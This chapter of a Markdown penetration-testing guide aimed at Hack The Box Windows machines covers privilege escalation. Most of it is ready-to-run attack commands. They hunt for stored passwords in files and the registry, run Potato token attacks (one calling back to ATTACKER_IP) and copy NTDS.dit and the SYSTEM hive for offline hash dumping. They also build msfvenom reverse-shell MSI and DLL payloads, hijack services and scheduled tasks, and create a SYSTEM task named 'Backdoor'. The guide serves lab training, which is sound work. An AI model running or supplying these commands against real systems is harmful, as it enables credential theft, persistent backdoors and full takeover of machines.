[◀ Prev: Initial Access — Foothold](06-initial-access.md) · [🏠 Index](README.md) · [Next: Easy Windows Machines ▶](08-easy-machines.md)

---

# 07 · Windows Privilege Escalation

## 7.1 Automated Enumeration — Run These First

```bash
# winPEAS — most comprehensive Windows privesc enumeration
# Download to target first
.\winPEASx64.exe
.\winPEASx64.exe windowscreds filesinfo
.\winPEASx64.exe 2>$null | Out-File C:\Temp\winpeas_out.txt

# Seatbelt — C# security-oriented host survey
.\Seatbelt.exe -group=all
.\Seatbelt.exe CredEnum WindowsCredentialFiles

# PowerUp — PowerShell privesc module
Import-Module .\PowerUp.ps1
Invoke-AllChecks | Out-File C:\Temp\powerup.txt

# AccessChk — service and file permission audit
.\accesschk.exe -uwcqv * /accepteula
.\accesschk.exe -uwdq C:\ /accepteula
```

## 7.2 Manual Privilege Escalation Checklist

```bash
# ── IDENTITY ─────────────────────────────────────────────────────────
whoami /all                     # User, groups, ALL privileges
net user $env:USERNAME          # Detailed account info
net localgroup administrators   # Who is in local admins

# ── SERVICES ─────────────────────────────────────────────────────────
Get-Service | Where-Object {$_.Status -eq 'Running'}
sc.exe query state= all
wmic service get name,displayname,pathname,startmode | findstr /i auto

# ── SCHEDULED TASKS ──────────────────────────────────────────────────
schtasks /query /fo LIST /v | findstr /i 'task name\|run as\|task to run'
Get-ScheduledTask | Where-Object {$_.Principal.RunLevel -eq 'Highest'}

# ── INSTALLED SOFTWARE ───────────────────────────────────────────────
Get-ItemProperty HKLM:\Software\Microsoft\Windows\CurrentVersion\Uninstall\* | Select
DisplayName,DisplayVersion
wmic product get name,version

# ── INTERESTING FILES ────────────────────────────────────────────────
dir /s /b C:\*.txt C:\*.xml C:\*.conf C:\*.ini 2>nul | findstr /i pass

C:\Users> cmd /c dir /s *pass* == *cred* == *vnc* == *config*

Get-ChildItem -Path C:\ -Include *.txt,*.xml,*.conf -Recurse -ErrorAction
SilentlyContinue | Select-String -Pattern 'password' | Select Path,LineNumber

# ── REGISTRY PASSWORDS ───────────────────────────────────────────────
reg query HKLM /f password /t REG_SZ /s
reg query HKCU /f password /t REG_SZ /s
reg query 'HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon'
reg query 'HKLM\SYSTEM\CurrentControlSet\Services\SNMP'

# ── NETWORK ──────────────────────────────────────────────────────────
ipconfig /all
netstat -ano
route print
```

## 7.3 Token Privilege Abuse — SeImpersonatePrivilege

Most Common Windows PrivEsc on HTB

SeImpersonatePrivilege is present on virtually all IIS web server service accounts, SQL Server service accounts, and many other Windows service accounts. If you get a shell as IIS_IUSRS, DefaultAppPool, NT AUTHORITY\NETWORK SERVICE, or a SQL service account, check whoami /priv first — this privilege grants an almost guaranteed path to SYSTEM via Potato attacks.

```bash
# Check for token privileges
whoami /priv
# Look for:
# SeImpersonatePrivilege     Enabled -> Potato attacks
# SeAssignPrimaryToken       Enabled -> Potato attacks
# SeBackupPrivilege          Enabled -> Read any file (NTDS.dit!)
# SeRestorePrivilege         Enabled -> Write any file
# SeDebugPrivilege           Enabled -> Read/write any process memory
# SeTakeOwnershipPrivilege Enabled -> Take ownership of any object
# SeLoadDriverPrivilege      Enabled -> Load kernel drivers
# SeManageVolumePrivilege    Enabled -> Volume management -> disk read

# ── POTATO ATTACKS (SeImpersonatePrivilege / SeAssignPrimaryToken) ──

# JuicyPotatoNG — Windows Server 2019 / Windows 10
.\JuicyPotatoNG.exe -t * -p 'C:\Windows\System32\cmd.exe' -a '/c whoami'
.\JuicyPotatoNG.exe -t * -p 'C:\Temp\shell.exe'    # trigger reverse shell

# PrintSpoofer — Windows Server 2019 / Windows 10 (via print spooler)
.\PrintSpoofer.exe -i -c cmd
.\PrintSpoofer.exe -c 'C:\Temp\shell.exe'

# GodPotato — universal, Windows Server 2012-2022
.\GodPotato.exe -cmd 'cmd /c whoami'
.\GodPotato.exe -cmd 'cmd /c C:\Temp\shell.exe'

# SweetPotato — combines multiple potato techniques
.\SweetPotato.exe -e EfsRpc -p C:\Temp\shell.exe

# RoguePotato — for when JuicyPotato fails (Windows 10 1809+)
.\RoguePotato.exe -r ATTACKER_IP -e 'cmd.exe /c C:\Temp\shell.exe' -l 9999
```

## 7.4 SeBackupPrivilege — Read Anything

```bash
# With SeBackupPrivilege — can read any file including NTDS.dit
whoami /priv | findstr SeBackupPrivilege

# Method 1: diskshadow + robocopy to extract NTDS.dit
# Create diskshadow script
$cmd = @'
set verbose on
set metadata C:\Temp\meta.cab
set context clientaccessible
begin backup
add volume c: alias cdrive
create
expose %cdrive% z:

end backup
'@
$cmd | Out-File -FilePath C:\Temp\shadow.dsh -Encoding ASCII
diskshadow /s C:\Temp\shadow.dsh
robocopy /b z:\windows\ntds . ntds.dit

# Method 2: reg save SYSTEM hive
reg save HKLM\SYSTEM C:\Temp\SYSTEM
# Download both files and extract offline:
# impacket-secretsdump -ntds ntds.dit -system SYSTEM LOCAL

# Method 3: BackupOperatorToDA tool (direct DA escalation)
# github.com/mpgn/BackupOperatorToDA
```

## 7.5 Unquoted Service Path

:: Find unquoted service paths wmic service get name,pathname | findstr /i auto | findstr /v '"' | findstr /v C:\Windows

:: PowerShell method

```bash
Get-WmiObject -class Win32_Service | Where-Object {$_.StartMode -eq 'Auto' -and
$_.PathName -notlike '"*' -and $_.PathName -notlike 'C:\Windows*'} | Select
Name,PathName

:: Example vulnerable path:
:: C:\Program Files\Custom App\service.exe
:: Windows tries: C:\Program.exe, C:\Program Files\Custom.exe, then full path

:: Place malicious binary at first unquoted space location
:: If writable: copy shell.exe 'C:\Program Files\Custom.exe'
:: Then restart the service
sc stop VulnerableService
sc start VulnerableService
```

## 7.6 Weak Service Permissions

```bash
# Find services current user can modify
.\accesschk.exe /accepteula -uwcqv * 2>nul
.\accesschk.exe /accepteula -uwcqv 'Authenticated Users' *

# PowerUp check
Get-ModifiableService | Format-List *

# If service binary path is writable:
# 1. Note current binary path: sc.exe qc VulnerableSvc
# 2. Copy malicious binary: copy shell.exe C:\path\to\service.exe
# 3. Restart service: sc.exe stop VulnerableSvc; sc.exe start VulnerableSvc

# If service config is writable (change binpath):
sc.exe config VulnerableSvc binpath= 'C:\Temp\shell.exe'
sc.exe stop VulnerableSvc

sc.exe start VulnerableSvc
```

## 7.7 AlwaysInstallElevated

:: Check registry keys — both must be 1

```bash
reg query HKCU\SOFTWARE\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated
reg query HKLM\SOFTWARE\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated

# If both = 1 — create malicious MSI on Kali
msfvenom -p windows/x64/shell_reverse_tcp LHOST=$LHOST LPORT=4444 -f msi -o
shells/privesc.msi

# Transfer to target and install
# msiexec /quiet /qn /i C:\Temp\privesc.msi

# PowerUp method
# Write-UserAddMsi -> creates adduser.msi
# Or: Invoke-AllChecks -> checks and exploits automatically
```

## 7.8 Scheduled Task Abuse

```bash
# Enumerate scheduled tasks running as higher privilege
schtasks /query /fo LIST /v
Get-ScheduledTask | Where-Object {$_.State -ne 'Disabled'} | Format-List
TaskName,TaskPath,Principal

# Check if task executable is writable
icacls 'C:\path\to\task_executable.exe'
# If (M) or (F) for current user -> overwrite with shell

# OR if task runs a script you can write to:
icacls 'C:\scripts\maintenance.bat'
# Append reverse shell command to script
Add-Content -Path 'C:\scripts\maintenance.bat' -Value 'cmd /c C:\Temp\shell.exe'

# Create new scheduled task (if SeCreateGlobalObjects or admin)
schtasks /create /sc onlogon /tn 'Backdoor' /tr 'C:\Temp\shell.exe' /ru SYSTEM
```

## 7.9 DLL Hijacking

```bash
# DLL search order: Known DLLs -> Side-by-side -> App dir -> System32 -> System ->
Windows

# Find missing DLLs with Procmon (on target):
# Filter: Result IS 'NAME NOT FOUND', Path ends with '.dll'

# OR with PowerSploit Find-ProcessDLLHijack
Import-Module .\Privesc.psd1
Find-ProcessDLLHijack | Format-List *

# Create malicious DLL on Kali

msfvenom -p windows/x64/shell_reverse_tcp LHOST=$LHOST LPORT=4444 -f dll -o
shells/hijack.dll

# Place DLL in application directory where the DLL is searched
# Restart the service or wait for it to load the DLL
```

---

[◀ Prev: Initial Access — Foothold](06-initial-access.md) · [🏠 Index](README.md) · [Next: Easy Windows Machines ▶](08-easy-machines.md)
